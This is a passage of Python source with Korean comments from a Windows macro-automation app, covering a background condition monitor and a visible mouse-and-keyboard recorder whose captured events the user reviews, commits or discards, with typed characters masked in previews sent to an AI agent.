                    # 쉰다"와 같은 뜻). 시간 조건은 예약 시각이 다가오면 _next_poll_delay가 촘촘히 좁힌다.
                    next_due[monitor_id] = time.monotonic() + next_delay

                    # For state tracking
                    prev_detected = self.condition_states.get(monitor_id, False)
                    self.condition_states[monitor_id] = is_detected

                    trigger_mode = monitor.get("trigger_mode") or cond.get("trigger_mode", "always")
                    should_trigger = False

                    if trigger_mode == "always" and is_detected:
                        should_trigger = True
                    elif trigger_mode == "appear" and is_detected and not prev_detected:
                        should_trigger = True
                    elif trigger_mode == "disappear" and not is_detected and prev_detected:
                        should_trigger = True

                    if should_trigger:
                        # Passing the monitor itself, since it contains the 'after_trigger' fields
                        last_fired[monitor_id] = time.monotonic()
                        self.triggered_condition = monitor
                        while (self.triggered_condition and self.is_running
                               and not stop_event.is_set()):
                            stop_event.wait(0.1)
                        break
            except Exception as e:
                # 여기는 배경 스레드라 print만 하면 패키징된 앱에서는 아무 데도 안 남는다.
                # 배경 트리거가 계속 실패하는데 사용자는 "반사 동작이 그냥 안 걸리네"로만
                # 보이던 문제. once_key로 묶어 초당 2회 반복돼도 알림이 도배되지 않게 한다.
                self._warn_step("배경 조건 감시 실패", e, once_key="cond_scan")
                # 실패한 차례를 쉬지 않고 되풀이하지 않게, 아직 다음 차례를 못 받은 감시는 기본 주기 뒤로 민다.
                retry_at = time.monotonic() + 0.5
                for monitor_id, _monitor, _cond in due_monitors:
                    if next_due.get(monitor_id, 0.0) <= time.monotonic():
                        next_due[monitor_id] = retry_at

            # 가장 가까운 다음 차례까지 쉰다(정지하면 stop_event가 바로 깨운다). 최대 1초마다 깨어
            # 일시중지·정지를 다시 확인한다.
            # 미뤄 둔 감시가 있으면 처리가 끝나는 대로 다시 확인하게 짧게 쉰다.
            upcoming = [next_due.get(monitor_id, 0.0) for monitor_id in valid_ids]
            delay = (min(upcoming) - time.monotonic()) if upcoming else 1.0
            stop_event.wait(max(0.0, min(delay, 0.05 if held_back else 1.0)))

    


    
    def _record_start_was_cancelled(self):
        event = getattr(self, "_record_cancel_event", None)
        return event is not None and event.is_set()

    def start_recording(self):
        if self.is_running or self.is_recording or self._record_start_was_cancelled():
            return False
        if str(getattr(self, "state", "IDLE")).startswith("WAITING_"):
            return False
        # 안내문·클릭 표시 창을 **녹화를 켜기 전에** 띄운다. 이 창은 뜨는 데 1~3초가 걸리는데
        # (안내문의 🔴 때문에 Tk가 이모지 글꼴을 찾는다), 예전엔 녹화를 먼저 켜고 나서 띄워서
        # 그 사이의 클릭은 녹화는 되는데 표시가 안 나왔다. 안내문이 보이면 녹화 중이다.
        # 앞 녹화의 창이 혹시 남아 있으면 먼저 닫는다 - 덮어쓰면 아무도 못 닫는 창이 된다.
        leftover = getattr(self, "_recording_overlay", None)
        self._recording_overlay = None
        if leftover is not None:
            try:
                leftover.close()
            except Exception as e:
                self._log_and_notify("이전 녹화 오버레이 정리 실패", e)
        try:
            import backend.recording_overlay as ro
            overlay = ro.RecordingOverlay(self.RECORDING_PROMPT)
        except Exception as e:
            overlay = None
            self._log_and_notify("녹화 오버레이 초기화 실패 (화면 표시 없이 녹화는 계속됨)", e)

        if getattr(self, "record_click_snaps", True):
            from PIL import ImageGrab  # noqa: F401 - 처음 불러올 때 0.2초쯤 걸린다. 첫 클릭 때가 아니라 여기서 치른다
        if self._record_start_was_cancelled():
            self._close_recording_resources(overlay, None, None)
            return False
        self.recorded_steps = []
        self._pending_key_downs = {}
        self._record_blocked_keys.clear()
        self._record_key_names.clear()
        self._record_button_blocks.clear()
        self._record_button_presses.clear()
        self._record_late_key_ups = []
        self._record_in_own_window = False     # 마지막으로 누른 곳이 RUNNIVE 본 창인가
        self._record_pauses = []
        self._record_skipped_buttons = False
        self._last_move_sample = None
        # 첫 키를 칠 때 맨 앞 창의 한/영 상태(재생 직전에 맞춘다, _match_recorded_ime).
        self._record_ime_hangul = None
        self._record_keyboard_layout = None
        self._record_ime_checked = False
        # Caps Lock은 녹화를 시작할 때 것을 적는다 - 첫 키가 Caps Lock이면 처리할 때는 이미 바뀌어 있다.
        self._record_caps_lock = window_utils.caps_lock_on()
        self._record_relative_origin = self._current_cycle_record_origin()
        
        mouse_handler = keyboard_handler = None
        hook_token = object()
        if not self._record_start_was_cancelled():
            try:
                import mouse
                mouse_handler = mouse.hook(lambda event: self._on_mouse_recorded_event(event, hook_token))
            except Exception as e:
                self._log_and_notify("마우스 훅 등록 실패 (녹화가 마우스 입력을 캡처하지 못할 수 있음)", e)

        if not self._record_start_was_cancelled():
            try:
                import keyboard
                keyboard_handler = keyboard.hook(lambda event: self._on_keyboard_recorded_event(event, hook_token))
            except Exception as e:
                self._log_and_notify("키보드 훅 등록 실패 (녹화가 키보드 입력을 캡처하지 못할 수 있음)", e)

        # Callbacks registered during setup see an inactive recorder until publication.
        with self._record_event_lock:
            ready = (mouse_handler is not None or keyboard_handler is not None) and not self._record_start_was_cancelled()
            if ready:
                self.mouse_hook_handler = mouse_handler
                self.keyboard_hook_handler = keyboard_handler
                self._record_hook_token = hook_token
                self._record_hook_active_since = time.time()
                self._record_wheel_remainder = 0
                self._recording_overlay = overlay
                self.recording_paused = False
                self.recording_started_at = time.monotonic()
                self._recording_active_seconds = 0.0
                self.is_recording = True

        if not ready:
            self._close_recording_resources(overlay, mouse_handler, keyboard_handler)
            if not self._record_start_was_cancelled() and self.update_status:
                self.update_status(
                    "녹화를 시작할 수 없습니다. 마우스와 키보드 입력 훅에 모두 연결하지 못했습니다.")
            return False

        if self.update_status:
            missing = []
            if mouse_handler is None:
                missing.append("마우스")
            if keyboard_handler is None:
                missing.append("키보드")
            suffix = f" - {', '.join(missing)} 입력은 캡처할 수 없음" if missing else ""
            self.update_status(f"🔴 녹화 중 (0개 이벤트 캡처됨){suffix}")
        return True

    def _recording_elapsed(self):
        """Return active time with the recording event lock held."""
        elapsed = self._recording_active_seconds
        if self.recording_started_at is not None:
            elapsed += time.monotonic() - self.recording_started_at
        return max(0.0, elapsed)

    def get_recording_progress(self):
        with self._record_event_lock:
            return {
                "is_recording": self.is_recording,
                "recording_paused": self.recording_paused,
                "recorded_event_count": len(self.recorded_steps) if self.is_recording else 0,
                "recording_elapsed_sec": self._recording_elapsed() if self.is_recording else 0.0,
            }

    RECORD_STATUS_MIN_SECONDS = 0.25

    def _recording_progress_status(self):
        """'🔴 녹화 중... (n개)'는 초당 4번까지만 보낸다(4차 점검 G7) - '이동도 녹화'면 이벤트마다 상태를 모든 창에 보냈다."""
        if not getattr(self, "update_status", None):
            return
        now = time.monotonic()
        if now - getattr(self, "_record_status_at", 0.0) < self.RECORD_STATUS_MIN_SECONDS:
            return
        self._record_status_at = now
        self.update_status(f"🔴 녹화 중 ({len(self.recorded_steps)}개 이벤트 캡처됨)")

    def _deliver_recorded_event(self, handler, event, hook_token):
        with self._record_event_lock:
            if hook_token is not None and hook_token is not self._record_hook_token:
                return
            # Both installed input libraries time-stamp hooks with Unix seconds before dispatch.
            old_input = (
                hook_token is not None and self._record_hook_active_since is not None
                and event.time <= self._record_hook_active_since
            )
            return handler(event, self.recording_paused or old_input)

    def _on_mouse_recorded_event(self, event, hook_token=None):
        return self._deliver_recorded_event(self._on_mouse_recorded_event_locked, event, hook_token)

    def _pressed_own_window(self, point):
        """RUNNIVE 본 창을 누르는가('녹화 종료' 단추 등). 재생은 그런 클릭을 거절하고 멈추므로(_stop_if_own_window_covers)
        녹화에도 넣지 않는다. 확인할 수 없으면 예전처럼 녹화한다."""
        check = getattr(self, "own_window_cover_callback", None)
        try:
            return bool(check and check(*point))
        except Exception:
            return False

    def _typing_in_own_window(self):
        """RUNNIVE 본 창을 눌러 놓고 거기에 치는 중인가. 클릭만 빼면 그 글자가 재생할 때 다른 프로그램에 들어간다.
        본 창에 끼운 브라우저를 눌렀으면 맨 앞은 본 창이어도 여기 해당하지 않는다."""
        check = getattr(self, "own_window_cover_callback", None)
        try:
            return bool(getattr(self, "_record_in_own_window", False) and check and check())
        except Exception:
            return False

    def _on_mouse_recorded_event_locked(self, event, ignore_input):
        if not self.is_recording or self._record_start_was_cancelled():
            return

        import mouse
        import time
        import math

        if isinstance(event, mouse.ButtonEvent):
            if event.button not in ("left", "right", "middle"):
                # 옆 단추(뒤로·앞으로)는 재생할 방법이 없다. 예전엔 재생이 그 자리를 좌클릭했다.
                self._record_skipped_buttons = self._record_skipped_buttons or not ignore_input
                return
            blocked = ignore_input or self._record_button_blocks.get(event.button, False)
            if event.event_type in ("down", "double"):
                own = self._pressed_own_window(mouse_event_point(event, mouse))
                self._record_in_own_window = own
                blocked = blocked or own
                self._record_button_blocks[event.button] = blocked
            elif event.event_type == "up":
                self._record_button_blocks.pop(event.button, None)
            if blocked:
                return
        if ignore_input:
            return

        if isinstance(event, mouse.ButtonEvent):
            if event.event_type in ("down", "double"):
                x, y = mouse_event_point(event, mouse)
                # 👁 누른 자리의 작은 그림(4차 점검 D8). 훅 함수가 아니라 이벤트 처리 스레드라 OS 훅을 늦추지 않는다.
                if self._scene_capture:
                    self._scene_capture.event(event)
                # 처리가 밀렸으면 이미 바뀐 화면이 찍힌다. 틀린 그림은 재생을 멈추게 하므로 없는 편이 낫다.
                late = time.time() - event.time > self.CLICK_SNAP_MAX_DELAY
                snap = self._grab_click_snap(x, y) if getattr(self, "record_click_snaps", True) and not late else None
                self._record_button_presses[event.button] = {
                    "timestamp": event.time, "path": [(x, y)], "snap": snap,
                }
            elif event.event_type == "up":
                pressed = self._record_button_presses.pop(event.button, None)
                if pressed is None:
                    return
                up_x, up_y = mouse_event_point(event, mouse)
                path = pressed["path"]
                x, y = path[0]
                duration_ms = (event.time - pressed["timestamp"]) * 1000.0
                overlay = getattr(self, "_recording_overlay", None)

                released_at = (up_x, up_y)
                if event.button == "left" and path[-1] != released_at:
                    path.append(released_at)
                is_drag = event.button == "left" and any(math.hypot(px - x, py - y) > 8.0 for px, py in path)
                step = {
                    "type": event.button, "x": x, "y": y, "duration_ms": duration_ms,
                    "path": None, "timestamp": pressed["timestamp"],
                }
                if is_drag:
                    step.update(type="drag", end_x=up_x, end_y=up_y, path=path)
                    if self._scene_capture:
                        self._scene_capture.event(event, drag_start=pressed["timestamp"])
                elif pressed["snap"]:
                    step["snap"] = pressed["snap"]
                # 끌기는 놓기 전에 뗀 대로 둔다(탐색기에서 이동이 복사로 바뀐다). 키를 뗀 뒤에 누른 단추도 조합이 아니다.
                if is_drag or any(up["time"] <= pressed["timestamp"] for up in self._record_late_key_ups):
                    self._flush_late_key_ups()
                self.recorded_steps.append(step)
                self._flush_late_key_ups(after=event.time)
                if overlay is not None:
                    overlay.add_marker(x, y, "Drag Start" if is_drag else f"Click ({event.button})")
                    if is_drag:
                        overlay.draw_path(path)
                self._recording_progress_status()

        elif isinstance(event, mouse.MoveEvent):
            left = self._record_button_presses.get("left")
            if left is not None:
                path = left["path"]
                if path[-1] != (event.x, event.y):
                    path.append((event.x, event.y))
            elif getattr(self, "record_capture_mouse_move", False) and not self._record_button_blocks:
                # 버튼을 누르지 않은 순수 이동. hover로 메뉴가 펼쳐지거나 툴팁이 유지되는 UI는
                # 이게 없으면 녹화로 재현이 아예 불가능하다. 다만 이동 이벤트는 초당 수백 개가
                # 쏟아지므로 시간·거리 임계값으로 솎아낸다(안 그러면 목록이 수천 줄이 된다).
                last = self._last_move_sample
                if last is not None:
                    dt = event.time - last[0]
                    if dt < self.record_move_min_interval:
                        return
                    if math.hypot(event.x - last[1], event.y - last[2]) < self.record_move_min_dist:
                        return
                self._last_move_sample = (event.time, event.x, event.y)
                self.recorded_steps.append({
                    "type": "move", "x": event.x, "y": event.y,
                    "duration_ms": 0.0, "path": None, "timestamp": event.time,
                })
                if self._scene_capture:
                    self._scene_capture.event(event, motion=True)
                self._recording_progress_status()
        
        elif isinstance(event, mouse.WheelEvent):
            # The Windows hook reports fractional notches. Recover the original integer units.
            units = round(event.delta * window_utils.WHEEL_DELTA)
            total_units = self._record_wheel_remainder + units
            notches, remainder = divmod(abs(total_units), window_utils.WHEEL_DELTA)
            self._record_wheel_remainder = -remainder if total_units < 0 else remainder
            if not notches:
                return

            self._flush_late_key_ups()
            x, y = mouse_event_point(event, mouse)
            step_type = "scroll_up" if total_units > 0 else "scroll_down"
            if self._scene_capture:
                self._scene_capture.event(event)
            for _ in range(notches):
                self.recorded_steps.append({
                    "type": step_type,
                    "x": x, "y": y,
                    "duration_ms": 100.0,
                    "path": None,
                    "timestamp": event.time,
                })
            if getattr(self, '_recording_overlay', None):
                self._recording_overlay.add_marker(x, y, "Scroll")
            self._recording_progress_status()

    def drop_recorded_hotkey(self, combo):
        """'키 하나 더'(예: ctrl+alt+p)로 녹화를 잠시 멈추거나 끝낼 때 그 조합을 누른 키가 녹화에 남지 않게 한다(2026-12-05).

        F10·Pause처럼 한 키짜리 단축키는 RECORDING_RESERVED_KEYS로 아예 안 들어가지만, 조합의 ctrl·alt·글자는 평소엔
        기록해야 하는 키라 미리 뺄 수 없다. 그대로 두면 재생할 때 대상 프로그램에 ctrl·alt를 한 번씩 누른다(Alt는 메뉴를 연다).
        단축키 처리와 녹화 기록 중 어느 쪽이 먼저 불릴지 몰라 둘 다 막는다: 지금 누르고 있는 조합 키는 걷어내고, 곧 올 누름은
        한 번 버린다. 이미 뗀 키는 이름이 같아도 앞서 한 입력이라 건드리지 않는다(Ctrl+S 바로 뒤의 조합키가 Ctrl의 뗌을 지웠다)."""
        keys = {_bare_key_name(p) for p in str(combo or "").lower().split("+") if p.strip()}
        if not keys or not getattr(self, "is_recording", False):
            return
        with self._record_event_lock:
            if getattr(self, "_record_late_key_ups", None):
                self._flush_late_key_ups()
            held = {k for k in self._pending_key_downs if _bare_key_name(k) in keys}
            _release_open_holds(self.recorded_steps, self._pending_key_downs, held)
            self._record_blocked_keys.update(held)
            self._drop_hotkey_keys = (keys - {_bare_key_name(k) for k in self._record_blocked_keys},
                                      time.monotonic() + 0.6)

    def _on_keyboard_recorded_event(self, event, hook_token=None):
        return self._deliver_recorded_event(self._on_keyboard_recorded_event_locked, event, hook_token)

    def _on_keyboard_recorded_event_locked(self, event, ignore_input):
        if not self.is_recording or self._record_start_was_cancelled():
            return
        
        # 녹화 종료는 F8이다 (server.py의 on_f8 핫키가 toggle_record()를 부른다 - 창 복원과
        # engine.state 전환, 상태 브로드캐스트까지 거기서 처리된다). 예전엔 여기서 F10을 가로채
        # 자기 서버로 HTTP POST를 날려 녹화를 끄는 중복 안전망이 있었는데, 녹화 종료가 F10→F8로
        # 옮겨진 뒤로는 "문서엔 F10=매크로 정지인데 실제로는 녹화도 꺼진다"는 불일치만 남아서
        # 제거했다. 같은 이유로 F8을 여기서 다시 처리하면 안 된다 - 위 핫키와 이중 토글이 되어
        # 정지 직후 새 녹화가 시작된다.
        name = event.name
        if not isinstance(name, str):
            return
        key = _recorded_key_identity(name)
        if not key or key in RECORDING_RESERVED_KEYS:
            return
        is_down = event.event_type == "down"
        scan = getattr(event, "scan_code", 0)
        if scan and scan not in (29, 56):   # Ctrl·Alt는 왼쪽·오른쪽이 같은 번호다. 이름이 바뀌지도 않는다.
            # Shift를 먼저 떼면 누를 땐 '!', 뗄 땐 '1'로 온다. 뗄 때까지 누를 때 이름으로 본다.
            switch = (scan, getattr(event, "is_keypad", False))
            name = (self._record_key_names.setdefault(switch, name) if is_down
                    else self._record_key_names.pop(switch, name))
            key = _recorded_key_identity(name)
        drop = getattr(self, "_drop_hotkey_keys", None)
        if is_down and drop and time.monotonic() < drop[1] and _bare_key_name(name) in drop[0]:
            drop[0].discard(_bare_key_name(name))
            ignore_input = True   # 방금 누른 '키 하나 더'(예: ctrl+alt+p)의 나머지 - drop_recorded_hotkey 참고
        if is_down and not ignore_input and key not in self._pending_key_downs and self._typing_in_own_window():
            ignore_input = True
        if ignore_input or key in self._record_blocked_keys:
            if is_down:
                self._record_blocked_keys.add(key)
            else:
                self._record_blocked_keys.discard(key)
            return
        import mouse
        x, y = mouse.get_position()
        # 누르고 있는 다른 키의 자동 반복은 새 입력이 아니다 - 그때 풀면 Ctrl+Shift+클릭이 Shift+클릭이 된다.
        if is_down and (key not in self._pending_key_downs or any(up["key"] == key for up in self._record_late_key_ups)):
            self._flush_late_key_ups()
        if is_down and not getattr(self, "_record_ime_checked", True):
            # 첫 키 - 그때 맨 앞 창(입력 대상)의 한/영을 적어 둔다. 녹화한 'abc'가 한글 모드 창에서 'ㅁㅠㅊ'로
            # 들어가고, 녹화한 한/영 키는 '바꾸기'라 시작 상태가 다르면 거꾸로 뒤집힌다.
            self._record_ime_checked = True
            if event.name.lower() not in HANGUL_TOGGLE_KEYS:
                self._record_ime_hangul = window_utils.ime_hangul()
            self._record_keyboard_layout = window_utils.keyboard_layout()

        # 다른 입력과 겹치지 않은 키는 탭으로 합친다. 누른 채 다른 입력을 했다면 뗌까지 남긴다.
        compact = not getattr(self, "record_capture_key_up", False)
        if is_down:
            held = self._pending_key_downs.setdefault(key, [])
            kind = "key_tap" if compact else "key_down"
            if held and compact:
                if _bare_key_name(key) in _NO_REPEAT_KEYS or key in HANGUL_TOGGLE_KEYS:
                    return   # 누른 채 두는 키의 되풀이는 하는 일이 없다.
                # 누르고 있으면 Windows가 누름을 되풀이해 보낸다. 버리면 지우개를 길게 눌러 지운 글이 한 글자만 지워진다.
                kind = self.recorded_steps[held[0]]["type"] = "key_down"
            held.append(len(self.recorded_steps))
        else:
            held = self._pending_key_downs.get(key)
            if not held:
                return   # 시작 또는 재개 전의 누름은 뗌만 따로 남기지 않는다.
            pressed_at = self.recorded_steps[held[0]]["timestamp"]
            up = {"key": key, "name": name, "x": x, "y": y, "time": event.time}
            if (_bare_key_name(key) in _COMBO_KEYS
                    and any(press["timestamp"] >= pressed_at for press in self._record_button_presses.values())):
                # 클릭은 단추를 뗄 때 목록에 들어간다. 지금 뗌을 적으면 그 앞에 놓여 Ctrl+클릭이 그냥 클릭이 된다.
                if self._scene_capture:
                    self._scene_capture.event(event, keyboard=True)
                self._record_late_key_ups.append(up)
                return
            if self._record_key_up(up) and self._scene_capture:
                self._scene_capture.event(event, keyboard=True)
            self._recording_progress_status()
            return

        if self._scene_capture:
            self._scene_capture.event(event, keyboard=True)
        self.recorded_steps.append({
            "type": kind, "key": name, "x": x, "y": y,
            "duration_ms": 0, "path": None, "timestamp": event.time,
        })
        if getattr(self, "_recording_overlay", None):
            self._recording_overlay.add_marker(x, y, f"Key ({name})")
        self._recording_progress_status()

    def _record_key_up(self, up, after=0.0):
        """뗌을 적는다. 누른 뒤 다른 입력이 없었으면 누름 하나(탭)로 합치고 False. after: 이 시각 전에는 떼지 않는다."""
        held = self._pending_key_downs.pop(up["key"], None)
        if not held:
            return False
        start = self.recorded_steps[held[0]]
        if start["type"] == "key_tap":
            if held[0] == len(self.recorded_steps) - 1:
                start["duration_ms"] = max(0.0, (up["time"] - start["timestamp"]) * 1000.0)
                return False
            start["type"] = "key_down"
        step = {
            "type": "key_up", "key": up["name"], "x": up["x"], "y": up["y"],
            "duration_ms": 0, "path": None, "timestamp": up["time"],
        }
        if after > up["time"]:
            step["at"] = after      # timestamp는 장면 사진을 찾는 열쇠라 그대로 둔다(_recorded_step_time)
        self.recorded_steps.append(step)
        return True

    def _flush_late_key_ups(self, after=0.0):
        late, self._record_late_key_ups = self._record_late_key_ups, []
        for up in late:
            self._record_key_up(up, after)

    def _finish_recorded_keys(self):
        """Close recorded holds at stop while the event lock is held."""
        if not self._pending_key_downs:
            return
        stop_time = max(time.time(), max(step["timestamp"] for step in self.recorded_steps))
        for indices in reversed(self._pending_key_downs.values()):
            start = self.recorded_steps[indices[0]]
            start["type"] = "key_down"
            self.recorded_steps.append({
                "type": "key_up", "key": start["key"], "x": start["x"], "y": start["y"],
                "duration_ms": 0, "path": None, "timestamp": stop_time,
                "synthetic_release": True,
            })

    def stop_recording(self):
        """훅을 풀고, 캡처된 이벤트를 **대기 상태**로 옮긴다.

        예전엔 여기서 곧바로 화면 녹화 액션을 만들어 사이클에 붙여버려서, "마지막 몇 개는
        실수였는데" 같은 개입이 아예 불가능했다(🧩 분할은 확정된 뒤에나 쓸 수 있다). 이제
        확정은 commit_recording, 폐기는 discard_recording이 맡는다 - 그 사이에 UI가 목록을
        보여주고 고를 수 있다. 대기 버퍼는 확정/폐기 전까지 남으므로 중간에 창을 닫아도
        내용이 사라지지 않는다."""
        with self._record_event_lock:
            if not getattr(self, "is_recording", False):
                return 0
            capture, self._scene_capture = self._scene_capture, None
            if capture:
                capture.interrupt()
            self.is_recording = False
            self.recording_paused = False
            self.recording_started_at = None
            self._recording_active_seconds = 0.0
            # Every callback that passed the is_recording check has completed before this copy;
            # callbacks arriving afterwards acquire the same lock, see False, and return.
            captured = []
            if self._record_start_was_cancelled():
                self.recorded_steps.clear()
            else:
                self._flush_late_key_ups()
                self._finish_recorded_keys()
                captured = list(self.recorded_steps)
            if capture or getattr(self, "_human_review", False):
                recording_media.library.finish(capture, captured)
            for step in captured:
                paused = sum(gap for resumed, gap in self._record_pauses if step["timestamp"] >= resumed)
                if paused:
                    step["at"] = _recorded_step_time(step) - paused
            if captured:
                self._pending_record_steps = captured
                self._pending_record_review = None
                self._pending_record_input_context = self._current_recording_input_context()
            self._pending_key_downs.clear()
            self._record_blocked_keys.clear()
            self._record_button_blocks.clear()
            self._record_button_presses.clear()
            overlay = getattr(self, "_recording_overlay", None)
            mouse_handler = self.mouse_hook_handler
            keyboard_handler = self.keyboard_hook_handler
            self._recording_overlay = None
            self.mouse_hook_handler = None
            self.keyboard_hook_handler = None
            self._record_hook_token = None
            self._record_hook_active_since = None
            self._record_wheel_remainder = 0

        self._close_recording_resources(overlay, mouse_handler, keyboard_handler)
        n = len(captured)
        if self.update_status:
            if self._record_skipped_buttons:
                self.update_status(
                    f"녹화를 마쳤습니다. 이벤트 {n}개를 캡처했습니다. 마우스 옆 버튼(뒤로·앞으로)은 녹화할 수 없어 제외했습니다.")
            else:
                self.update_status(
                    f"녹화를 마쳤습니다. 캡처된 이벤트 {n}개를 확인하세요."
                    if n else "녹화를 마쳤습니다. 캡처된 이벤트가 없습니다.")
        return n

    def _close_recording_resources(self, overlay, mouse_handler, keyboard_handler):
        if overlay is not None:
            try:
                overlay.close()
            except Exception as e:
                self._log_and_notify("녹화 오버레이 종료 실패", e)

        if mouse_handler is not None:
            try:
                import mouse
                mouse.unhook(mouse_handler)
            except Exception as e:
                self._log_and_notify("녹화 마우스 훅 해제 실패", e)

        if keyboard_handler is not None:
            try:
                import keyboard
                keyboard.unhook(keyboard_handler)
            except Exception as e:
                self._log_and_notify("녹화 키보드 훅 해제 실패", e)

    def _current_cycle_record_origin(self):
        """지금 선택된 사이클에 창 바인딩이 켜져 있으면 그 창의 클라이언트 원점 (left, top),
        아니면 None. 녹화 좌표를 창 기준으로 저장할지 판단하는 데 쓴다(B-7).

        원점은 **녹화를 시작하는 순간**에 한 번만 잡는다. 녹화 도중 창을 옮기면 그 뒤 좌표는
        어긋나는데, 이는 상대 좌표라는 개념 자체의 한계다(어느 시점 기준인지 하나를 골라야
        한다). F8 캡처는 매번 그 순간의 창 위치를 쓰지만 녹화는 연속이라 시작 시점으로 고정한다."""
        idx = getattr(self, "current_cycle_idx", 0)
        cycles = getattr(self, "cycles", [])
        cyc = cycles[idx] if 0 <= idx < len(cycles) else {}
        wb = cyc.get("window_binding") or {}
        if not wb.get("enabled"):
            return None
        try:
            import window_utils
            맞는창 = windows_matching_binding(wb)
            # **녹화는 좌표를 통째로 굳힌다.** 기준 창을 잘못 잡으면 이번 녹화의 모든
            # 좌표가 엉뚱한 원점으로 저장되고, 그건 녹화를 다시 하는 수밖에 없다.
            # 막지는 않는다 - 방금 시작한 녹화를 거절하면 그것대로 잃는 것이 크다.
            말 = ambiguous_window_note(wb, 맞는창, "녹화할지")
            if 말 and self.update_status:
                self.update_status(
                    "⚠️ " + 말 + " 이번 녹화는 맨 앞 창을 기준으로 저장합니다.")
            info = 맞는창[0] if 맞는창 else None
            # 최소화된 창의 자리는 (-32000, -32000) 근처의 쓰레기값이라 기준이 될 수 없다(_bind_cycle_window와 같은 사정).
            minimized = bool(info) and window_utils.is_minimized(info["hwnd"])
            rect = window_utils.get_client_rect_on_screen(info["hwnd"]) if info and not minimized else None
        except Exception as e:
            self._log_and_notify("녹화용 창 위치 조회 실패 (절대 좌표로 녹화합니다)", e)
            return None
        if not rect:
            if self.update_status:
                self.update_status(
                    "⚠️ '창 안에서' 창이 최소화돼 있어 이번 녹화는 화면 절대 좌표로 저장됩니다. 창을 연 뒤 다시 녹화하세요."
                    if minimized else
                    "⚠️ '창 안에서' 창을 찾을 수 없어 이번 녹화는 화면 절대 좌표로 저장됩니다.")
            return None
        return (rect[0], rect[1])

    def get_pending_record_events(self, redact_text=False):
        """미리보기 모달이 쓰는 요약 목록. 저장 구조를 그대로 노출하지 않고 표시에 필요한
        것만 추려서 준다(원본은 _pending_record_steps에 그대로 남아 있다).

        redact_text: AI에게 주는 미리보기. 글자 키(한 글자짜리)는 무엇을 쳤는지 가린다 - 녹화 중
        사람이 친 비밀번호가 미리보기로 한 글자씩 AI에게 가던 길이다. Enter·Tab·Ctrl 같은 조작 키는
        그대로 보인다(어떤 동작인지 알아야 뺄 이벤트를 고른다)."""
        def key_text(key):
            key = str(key or "")
            return "(텍스트 - 가림)" if redact_text and len(key) == 1 else key

        out = []
        for i, st in enumerate(getattr(self, "_pending_record_steps", []) or []):
            t = st.get("type", "")
            if t == "drag":
                label = f"드래그 ({st.get('x')},{st.get('y')}) → ({st.get('end_x')},{st.get('end_y')})"
            elif t in ("left", "right", "middle"):
                names = {"left": "좌클릭", "right": "우클릭", "middle": "휠 클릭"}
                label = f"{names[t]} ({st.get('x')},{st.get('y')})"
            elif t in ("scroll_up", "scroll_down"):
                label = f"스크롤 {'위로' if t == 'scroll_up' else '아래로'} ({st.get('x')},{st.get('y')})"
            elif t == "key_tap":
                label = f"키 입력: {key_text(st.get('key', ''))}"
            elif t in ("key_down", "key_up"):
                label = f"키 {'누름' if t == 'key_down' else '뗌'}: {key_text(st.get('key', ''))}"
            elif t == "move":
                label = f"마우스 이동 → ({st.get('x')},{st.get('y')})"
            else:
                label = t or "알 수 없음"
            row = {"index": i, "type": t, "label": label,
                   "duration_ms": round(st.get("duration_ms", 0.0), 1)}
            if t == "key_up" and st.get("synthetic_release") is True:
                row["label"] += " (녹화 종료)"
                row["synthetic_release"] = True
            out.append(row)
        return out

    def get_pending_record_timeline(self):
        """녹화 검토 화면이 이벤트를 행동 단위로 묶고(연속 이동 → 경로, 같은 방향 휠 → ×N)
        화면 위치·시간을 보여 주는 데 쓰는 값. 원본 순서 그대로 하나씩이며, 원본은 건드리지
        않는다. 위 요약(get_pending_record_events)과 따로 두는 이유: 그쪽은 AI 에이전트의
        녹화 미리보기에도 나가는데, 좌표·경로까지 거기 실을 이유가 없다.

        t는 첫 이벤트로부터 지난 초. 드래그 경로는 표시용이라 40점까지만 솎아 준다."""
        out = []
        origin = None   # Earliest input time, including gestures added at release.
        for i, st in enumerate(getattr(self, "_pending_record_steps", []) or []):
            if not isinstance(st, dict):
                out.append({"index": i})
                continue
            try:
                ts = float(st.get("at", st.get("timestamp")))
                if not math.isfinite(ts):
                    ts = None
            except (TypeError, ValueError, OverflowError):
                ts = None
            # A drag's press time can precede events that were appended before its release.
            if ts is not None and (origin is None or ts < origin):
                origin = ts
            item = {"index": i, "x": st.get("x"), "y": st.get("y"), "t": ts}
            if st.get("key"):
                item["key"] = st.get("key")
            if st.get("type") == "drag":
                item["end_x"], item["end_y"] = st.get("end_x"), st.get("end_y")
                path = st.get("path") or []
                if len(path) > 40:
                    step = len(path) / 39.0
                    path = [path[min(len(path) - 1, int(round(k * step)))] for k in range(40)]
                item["path"] = [list(p) for p in path]
            out.append(item)
        if origin is not None:
            for item in out:
                if item.get("t") is not None:
                    relative = item["t"] - origin
                    item["t"] = round(relative, 3) if math.isfinite(relative) else None
        return out

    def _current_recording_input_context(self):
        return {
            "relative_origin": getattr(self, "_record_relative_origin", None),
            "keyboard_layout": getattr(self, "_record_keyboard_layout", None),
            "ime_hangul": getattr(self, "_record_ime_hangul", None),
            "caps_lock": getattr(self, "_record_caps_lock", None),
        }

    def get_pending_record_input_context(self):
        context = getattr(self, "_pending_record_input_context", None)
        return context if context is not None else self._current_recording_input_context()

    def discard_recording(self):
        """대기 중인 녹화를 버린다."""
        n = len(getattr(self, "_pending_record_steps", []) or [])
        self._pending_record_steps = []
        self._pending_record_review = None
        self._pending_record_input_context = None
        self.recorded_steps = []
        if self.update_status:
            self.update_status(f"녹화한 내용을 버렸습니다. (이벤트 {n}개)")
        return n

    def _pending_record_steps_after_exclusion(self, drop_indices):
        pending = getattr(self, "_pending_record_steps", []) or []
        drop = set(drop_indices or [])
        if not drop:
            return list(pending)
        # 누름·뗌 짝을 함께 빼야 다음 입력에 눌린 키가 남지 않는다.
        for group in self._record_key_groups(pending):
            if not drop.isdisjoint(group):
                drop.update(group)
        return [step for i, step in enumerate(pending) if i not in drop]

    def commit_recording(self, drop_indices=None):
        """대기 중인 이벤트로 화면 녹화 액션을 만들어 액션 풀 + 현재 사이클에 붙인다.
        drop_indices에 있는 인덱스는 제외한다(미리보기에서 지운 것들)."""
        pending_count = len(getattr(self, "_pending_record_steps", []) or [])
        steps = self._pending_record_steps_after_exclusion(drop_indices)
        # **만든 뒤에 비운다.** 예전에는 먼저 비우고 만들어서, 만드는 중에 오류가 나면
        # 방금 녹화한 것이 통째로 사라졌다(다시 확정할 방법이 없다). stop_recording의
        # 주석이 "대기 버퍼는 확정/폐기 전까지 남는다"고 약속하는데 그게 깨진다.
